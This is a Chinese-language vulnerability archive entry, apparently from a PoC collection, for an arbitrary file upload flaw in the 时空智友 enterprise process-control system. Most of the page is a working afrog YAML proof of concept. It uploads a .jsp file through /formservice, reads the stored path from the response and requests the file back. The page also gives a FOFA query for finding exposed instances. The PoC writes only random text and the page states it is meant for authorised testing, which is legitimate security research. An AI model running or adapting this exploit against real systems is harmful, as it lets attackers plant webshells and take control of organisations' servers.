---
title: 'shikongzhiyou-formservice-upload-file: 时空智友企业流程化管控系统 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 时空智友
product: 时空智友企业流程化管控系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikongzhiyou-formservice-upload-file.yaml
biupoc_url: https://poc.biu.life/ti/zytY2lzWRpOX-UURirB_k4VUPzAqYu8y_Z2IM3Te4WnOAFGxr1_y1R0YXf-q30g-cbiNmxLGLmr-1F-WBvTHzOtpEMJKRWp4eBDWLns9bC2eM2pyMwviDhkSRas6JOSZkv4CI-fH8R8pLSEm4ZFZEU2Pf4qn1qLhmF7UM_qcH0Arog
references:
- https://zhuanlan.zhihu.com/p/657691422
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fupdater.uploadStudioFile%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/nnn2188185/article/details/133150748
- https://github.com/wudijun/skzy
- https://cn-sec.com/archives/1995934.html
- https://blog.csdn.net/nnn2188185/article/details/143196035
- https://cn-sec.com/archives/3307480.html
- https://blog.csdn.net/m0_46381222/article/details/143319717
- https://www.ddpoc.com/DVB-2024-7345.html
- https://cn-sec.com/archives/2901511.html
- https://github.com/Vme18000yuan/FreePOC
---

# shikongzhiyou-formservice-upload-file: 时空智友企业流程化管控系统 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zytY2lzWRpOX-UURirB_k4VUPzAqYu8y_Z2IM3Te4WnOAFGxr1_y1R0YXf-q30g-cbiNmxLGLmr-1F-WBvTHzOtpEMJKRWp4eBDWLns9bC2eM2pyMwviDhkSRas6JOSZkv4CI-fH8R8pLSEm4ZFZEU2Pf4qn1qLhmF7UM_qcH0Arog) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：时空智友企业流程化管控系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

时空智友企业流程化管控系统是一个用于企业流程管理和控制的软件系统。它旨在帮助企业实现流程的规范化、自动化和优化，从而提高工作效率、降低成本并提升管理水平。时空智友企业流程化管控系统存在文件上传漏洞，攻击者可以通过利用该漏洞获取系统的控制权。FOFA: body="时空智友企业信息管理"

## PoC

```yaml
id: shikongzhiyou-formservice-upload-file

info:
  name: 时空智友企业流程化管控系统 任意文件上传漏洞
  author: fgz
  severity: critical
  verified: true
  description: |
    时空智友企业流程化管控系统是一个用于企业流程管理和控制的软件系统。它旨在帮助企业实现流程的规范化、自动化和优化，从而提高工作效率、降低成本并提升管理水平。时空智友企业流程化管控系统存在文件上传漏洞，攻击者可以通过利用该漏洞获取系统的控制权。
    FOFA: body="时空智友企业信息管理"
  tags: shikongzhiyou,fileupload
  created: 2023/09/13

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(32)
  hostname: request.url.host

rules:
  r0:
    request:
      raw: |
        POST /formservice?service=attachment.write&isattach=false&filename={{randstr}}.jsp HTTP/1.1
        Host: {{hostname}}
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.198 Safari/537.36
        Content-Length: 32
        Accept-Encoding: gzip

        {{randbody}}
    expression: response.status == 200 && response.body.bcontains(b'<root>') && response.body.bcontains(b'xml version')
    output:
      search: '"<root>(?P<path>.*?)</root>".bsubmatch(response.body)'
      path: search["path"]

  r1:
    request:
      method: GET
      path: /form/temp/{{path}}
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_shikongzhiyou-formservice-upload-file-时空智友企业流程化管控系统-任意文件上传漏洞.yaml`](../../pocs/2025/2025_shikongzhiyou-formservice-upload-file-时空智友企业流程化管控系统-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikongzhiyou-formservice-upload-file.yaml
- https://zhuanlan.zhihu.com/p/657691422
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E6%97%B6%E7%A9%BA/%E6%97%B6%E7%A9%BA%E6%99%BA%E5%8F%8BERP%E7%B3%BB%E7%BB%9Fupdater.uploadStudioFile%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/nnn2188185/article/details/133150748
- https://github.com/wudijun/skzy
- https://cn-sec.com/archives/1995934.html
- https://blog.csdn.net/nnn2188185/article/details/143196035
- https://cn-sec.com/archives/3307480.html
- https://blog.csdn.net/m0_46381222/article/details/143319717
- https://www.ddpoc.com/DVB-2024-7345.html
- https://cn-sec.com/archives/2901511.html
- https://github.com/Vme18000yuan/FreePOC
